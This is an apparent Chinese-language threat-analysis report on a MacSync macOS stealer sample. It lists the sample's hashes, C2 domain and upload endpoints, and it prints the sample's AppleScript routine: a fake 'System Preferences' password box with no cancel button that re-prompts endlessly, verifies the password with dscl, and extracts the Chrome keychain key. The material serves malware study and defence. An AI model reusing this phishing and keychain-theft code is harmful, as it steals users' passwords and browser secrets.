# [sample] MacSync（f668ba17）多载体复合包嵌 AppleLake DMG 与 150 秒单按钮假密码框样本剖析

* **攻击类型**：密码框诱导（`macOS` 复合归档包 `DMG` / `zsh` / `osacript` / `Mach-O` + 无取消键单按钮 150 秒超时假系统设置密码框）
* **活跃时间与地区**：2026 年在野捕获（2026 年 12 月 6 日分析归档）· 面向全球 `macOS` 桌面端用户（原始档案未披露具体受害国家、感染数量与涉案金额）
* **涉事软件与样本**：
  * **恶意家族**：`MacSync`（样本代号 `M1B-01`）
  * **外层复合压缩包**：`f668ba1794464bcdb5a2428dfcc7230a3aaee208e917ef4b7d2a34e0d3ec3c22.zip`（`185,287` 字节，内含 `13` 个成员：`8` 个 `.sh` 多层压缩混淆脚本、`1` 个 `.vba` 宏、`1` 个 `.osacript`、`1` 个 `.dmg` 及 `2` 个无扩展名文件）
  * **内嵌核心成员与伪装应用**：
    * DMG 载体：`47a5467c35b34a28035d82ad75b75a3c1b26bdc6891e1e342db7d4a94f31ed82.dmg`（解压 `1.38 MB`，含安装背景引导图），内嵌伪装工具应用 `AppleLake.app`（`Info.plist`：`bundle_name="AppleLake"`、`bundle_id="com.utils.AppleLake"`、`LSUIElement=false`）
    * AppleScript 主体：`8809d3421c09669f88330adf3007b933abec13bf6ed105a785a97c7df2625301.osacript`
    * Mach-O 加载器：`f80ff072316e2d62490df743cbd5363bfb6ec5459409cc162d0602f7a1c607bb`（`8,936` 字节）
    * Shell 载荷代表：`93caa4d9bf4bf9412a2200afd334a5a839d8e488f8a7eda5c479bc9590757e6c.sh`（内含 C2 `montevalloapartments.com`）
  * **代码签名**：`AppleLake.app` 内层 `Mach-O` 为 Ad-hoc 签名（`signing_id="com.utils.AppleLake"`，无证书链、无 entitlements）
  * **C2 与协议模板**：`http://montevalloapartments.com/dynamic?txd=...`、`http://montevalloapartments.com/gate`（`.sh` 解码实测）；`Mach-O` 加载器含通用协议模板 `https://%s/dynamic?txd=%s`、`https://%s/dynamic?txd=%s&pwd=%s`、`https://%s/gate`
  * **硬编码认证凭据**：`api-key: 5190ef1733183a0dc63fb623357f56d6`
  * **本地暂存产物**：`/tmp/osalogging.zip`
  * **SHA-256 哈希**：`f668ba1794464bcdb5a2428dfcc7230a3aaee208e917ef4b7d2a34e0d3ec3c22`
  * **本地样本总库路径**：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/MacSync_f668ba179446_f668ba1794464bcdb5a2428dfcc7230a3aaee208e917ef4b7d2a34e0d3ec3c22.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/MacSync_f668ba1794464bcd.zip`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：复合归档投放与多层混淆脚本/DMG 启动伪装

* **行为序列与强迫交互**：
  1. 攻击者投递包含 13 个异构成员的复合 ZIP 压缩包，同时覆盖 `.dmg` 桌面安装盘、`.sh` 终端脚本、`.osacript` 原生脚本、`Mach-O` 加载器与 `.vba` 宏多种攻击面。
  2. 其中 8 个 `.sh` 文件均采用 `#!/bin/zsh` 与 `base64 -D <<'PAYLOAD_...' | gunzip` 嵌套 `eval` 的无文件压缩封装，解码后在内存拉起 `daemon_function()`；`AppleLake` DMG 则内置背景引导图并将自身注册为可见工具应用（`LSUIElement=false`、`com.utils.AppleLake`），以 Ad-hoc 签名诱导用户通过右键打开等方式绕过 Gatekeeper 拦截。
* **真实诱骗原话 / 界面文案**：原文未披露外层投递邮件或引导页的逐字文本（`.dmg` 内置安装背景引导图用于提示拖拽或运行 `AppleLake`）。

#### 阶段 2：空密码静默预检与高危前置假系统设置弹窗拦截

* **行为序列与强迫交互**：
  1. 核心 `.osacript` 载荷（`8809d342...osacript`）启动 `getpwd(username, writemind, provided_password)` 函数后，先静默检查传入凭据与空密码（`checkvalid(username, "")`）是否可直接通过认证；若当前账户无空密码，则立即进入 `repeat` 无限循环弹出原生假系统框。
  2. 弹窗直接引用 macOS 系统核心图标文件 `/System/Library/CoreServices/CoreTypes.bundle/Contents/Resources/LockedIcon.icns`（橙色系统挂锁图标），将窗口标题伪装为 `"System Preferences"`，提示需要更新或依赖组件才能启动应用。
  3. 对话框配置为**无取消按钮的单出口模式**（`buttons {"Continue"} default button "Continue"`），并设置高达 `150` 秒的超时时间（`giving up after 150`）与密文输入属性（`with hidden answer`），防止用户点击取消或短暂静置消退窗口。
* **真实诱骗原话 / 界面文案**：

> **【`.osacript` 实测原生 `display dialog` 索密文案】**
> * 标题：`"System Preferences"`（系统偏好设置）
> * 正文：`"Required Application Helper. Please enter password for continue."`（需要应用程序辅助工具。请输入密码以继续。）
> * 唯一按钮：`"Continue"`（继续，无 `Cancel` 按钮）

![阶段 2 实景 1（本机 macOS 15.8.3 Sequoia 真机 AI 交互实拍）：运行复合包内核心 `.osacript` 载荷 `8809d342...osacript` 后，弹出借 `LockedIcon.icns` 挂锁图标伪装、剥离取消键且仅保留单按钮 `Continue` 的 `System Preferences` 假密码框](../../../../assets/samples/macos/f668ba179446_sequoia_ai_step1.png)

![阶段 2 实景 2（本机 macOS 15.8.3 Sequoia 真机 AI 交互实拍）：输入错误口令 `wrong123` 回车后，`dscl . authonly` 校验失败立即原位重弹同款单按钮假密码框（随后实测按 `Esc` 键亦无法退出，形成强迫输入死循环）](../../../../assets/samples/macos/f668ba179446_sequoia_ai_step2.png)

#### 阶段 3：`dscl . authonly` 真伪核验与死循环重弹

* **行为序列与强迫交互**：
  1. 受害者在单按钮密码框提交口令后，脚本调用 `checkvalid(username, password_entered)`，执行系统目录工具 `dscl . authonly <username> <password_entered>` 实时核验密码是否正确。
  2. 若受害者留空或输入虚假密码，或者 150 秒超时到期，外层 `repeat` 循环在 `0ms` 内立即重弹同款 `"System Preferences"` 单按钮窗口，阻断正常退出路径，直至用户交出真实开机管理员密码。
* **真实诱骗原话 / 界面文案**：死循环重弹继续复用 `"Required Application Helper. Please enter password for continue."` 原话提示，直至认证成功。

#### 阶段 4：钥匙串提取、Chrome 主密钥窃取与假不兼容尾窗退场

* **行为序列与强迫交互**：
  1. 当 `dscl` 返回认证成功，脚本立即将明文开机密码写入暂存目录下的 `Password` 文件，并执行 `security 2>&1 > /dev/null find-generic-password -ga "Chrome" | awk "{print $2}"` 提取 Chrome `Safe Storage` 钥匙串主密钥，同时收割浏览器凭据、加密钱包及系统敏感文件。
  2. 复合包内的 `.sh` 与 `Mach-O` 载荷配套采用 `/tmp/osalogging.zip` 与 `/gate` 接口执行打包回传（例如 `93caa4...sh` 内置 `montevalloapartments.com` 与 10 MB 分片 `PUT /gate` 上传器）。
  3. 窃密及打包动作进入收尾阶段后，`.osacript` 主动弹出伪造的系统不兼容警告框，提示用户该 Mac 不支持此应用并建议重新下载，诱导受害者放弃排查并手动卸载/删除样本。
* **真实诱骗原话 / 界面文案**：

> **【`.osacript` 实测退场掩护 `display dialog` 原话】**
> * 标题：`"System Preferences"`（系统偏好设置）
> * 正文：`"Your Mac does not support this application. Try reinstalling or downloading the version for your system."`（您的 Mac 不支持此应用程序。请尝试重新安装或下载适用于您系统的版本。）
> * 按钮：`"ОК"`

---

### 真实样本静态逆向与代码对抗特征

1. **剥离取消键与 150 秒死循环 `osascript` 索密核心（实测 `8809d342...osacript` 第 115–153 行）**：
   ```applescript
   on checkvalid(username, password_entered)
       try
           set result to do shell script "dscl . authonly " & quoted form of username & space & quoted form of password_entered
           if result is not equal to "" then
               return false
           else
               return true
           end if
       on error
           return false
       end try
   end checkvalid

   on getpwd(username, writemind, provided_password)
       ...
       if checkvalid(username, "") then
           set result to do shell script "security 2>&1 > /dev/null find-generic-password -ga \"Chrome\" | awk \"{print $2}\""
           writeText(result as string, writemind & "masterpass-chrome")
           return ""
       else
           repeat
               set imagePath to "/System/Library/CoreServices/CoreTypes.bundle/Contents/Resources/LockedIcon.icns" as POSIX file
               set result to display dialog "Required Application Helper. Please enter password for continue." default answer "" with icon imagePath buttons {"Continue"} default button "Continue" giving up after 150 with title "System Preferences" with hidden answer
               set password_entered to text returned of result
               if checkvalid(username, password_entered) then
                   writeText(password_entered, writemind & "Password")
                   return password_entered
               end if
           end repeat
       end if
   end getpwd
   ```

2. **多载体复合打包与 `AppleLake` DMG 结构特征**：
   * 归档内共含 `13` 个成员，同时打包了 8 个 `base64 -D <<'PAYLOAD_...' | gunzip | eval` 的 `.sh` 加载器（如 `93caa4...sh` 指向 `montevalloapartments.com`）、`8,936` 字节 `Mach-O` 下载器（`f80ff072...`）、`.vba` 宏与 `47a5467c...dmg`。
   * `DMG` 内部带背景引导图（`has_bg_image=true`），内含应用束 `Info.plist` 声明 `bundle_id="com.utils.AppleLake"`、`bundle_name="AppleLake"`、`LSUIElement=false`，`Mach-O` 采用 Ad-hoc 签名并链接 `libcurl.4` 与 `_system` 符号。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无外部独立网页报告（本篇依据 MalwareBazaar 收录实测复合样本 `M1B-01` 解包逆向编写，相关事件背景见同目录下 `[事件] Odyssey与MacSync窃密器结合ClickFix与SwiftUI假弹窗接管macOS窃密市场.md`）。
* **真实下载样本**：
  * SHA-256：`f668ba1794464bcdb5a2428dfcc7230a3aaee208e917ef4b7d2a34e0d3ec3c22`
  * 本地样本总库路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/MacSync_f668ba179446_f668ba1794464bcdb5a2428dfcc7230a3aaee208e917ef4b7d2a34e0d3ec3c22.zip`
  * 本地解包载荷路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/MacSync_f668ba1794464bcd.zip`
